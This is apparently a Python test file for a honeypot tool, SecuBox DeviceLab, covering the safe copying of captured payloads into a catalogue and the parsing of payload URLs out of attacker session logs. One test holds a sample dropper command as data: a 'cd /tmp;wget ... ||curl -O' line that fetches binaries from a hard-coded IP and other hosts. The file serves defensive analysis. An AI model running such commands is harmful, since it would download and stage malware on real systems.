# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4655 : charge déjà relayée par le banc copiée dans le catalogue du passage DeviceLab."""
import hashlib
import json
import os
import subprocess
from pathlib import Path

from devicelab import passage

PKG = Path(__file__).resolve().parents[1]
CTL = PKG / "sbin" / "secubox-devicelabctl"
ID = "20261210201518-98f4f999"
BANC_ID = "20261210113041-7b188544"
CHARGE = b"\x7fELF" + b"x" * 1000


def _racine(tmp_path, octets=len(CHARGE), verdict="relaye", dest="119.187.230.195/i", port=52039, lien=False):
    r = tmp_path / "r"
    (r / "data/devicelab/passages" / ID).mkdir(parents=True)
    b = r / "var/lib/secubox-sas-banc/passages" / BANC_ID
    (b / "catalogue").mkdir(parents=True)
    (b / "flux.jsonl").write_text(json.dumps({"proto": "http", "dest": dest, "port": port, "octets": octets,
                                              "verdict": verdict}) + "\n")
    if lien:
        (tmp_path / "secret").write_bytes(CHARGE)
        os.symlink(tmp_path / "secret", b / "catalogue" / "i")
    else:
        (b / "catalogue" / "i").write_bytes(CHARGE)
    return r


def _ctl(r, *args):
    env = {"SECUBOX_DEVICELAB_ESSAI": str(r), "PATH": "/usr/bin:/bin"}
    return subprocess.run([str(CTL), "catalogue-tirer", *args], capture_output=True, text=True, env=env)


def test_charge_relayee_copiee_et_auditee(tmp_path):
    r = _racine(tmp_path)
    p = _ctl(r, ID, "119.187.230.195", "52039", "i")
    assert p.returncode == 0, p.stderr
    sha = hashlib.sha256(CHARGE).hexdigest()
    assert p.stdout.strip() == sha
    f = r / "data/devicelab/passages" / ID / "catalogue" / "i"
    assert f.read_bytes() == CHARGE and (f.stat().st_mode & 0o777) == 0o640
    audit = (r / "var/log/secubox/audit.log").read_text()
    assert '"event":"devicelab_catalogue"' in audit and sha in audit


def test_refus_si_autre_hote_port_taille_ou_lien(tmp_path):
    for i, (kw, args) in enumerate([({}, ("1.2.3.4", "52039", "i")), ({}, ("119.187.230.195", "80", "i")),
                                    ({"octets": 5}, ("119.187.230.195", "52039", "i")),
                                    ({"verdict": "refuse"}, ("119.187.230.195", "52039", "i")),
                                    ({"lien": True}, ("119.187.230.195", "52039", "i"))]):
        r = _racine(tmp_path / str(i), **kw)
        p = _ctl(r, ID, *args)
        assert p.returncode == 1, (kw, args)
        assert not (r / "data/devicelab/passages" / ID / "catalogue" / "i").exists()


def test_arguments_invalides(tmp_path):
    r = _racine(tmp_path)
    for args in [("x", "1.2.3.4", "80", "i"), (ID, "a b", "80", "i"), (ID, "h", "0", "i"), (ID, "h", "70000", "i"),
                 (ID, "h", "80", "../i"), (ID, "h", "80", ".i"), (ID, "h", "80", "a..b")]:
        assert _ctl(r, *args).returncode == 2, args


def test_urls_de_la_session():
    info = {"commandes": [{"commande": "cd /tmp;wget http://119.187.230.195:52039/i ||curl -O "
                                       "http://119.187.230.195:52039/i;tftp -g x;wget https://ex.am-ple.net/a/b.sh?x=1"},
                          {"commande": "wget http://h/../..;ftp://f.example/m.arm7 http://1.2.3.4:99999/z"}]}
    assert passage._charges_de_session(info) == [("119.187.230.195", 52039, "i"), ("ex.am-ple.net", 443, "b.sh"),
                                                  ("f.example", 21, "m.arm7")]
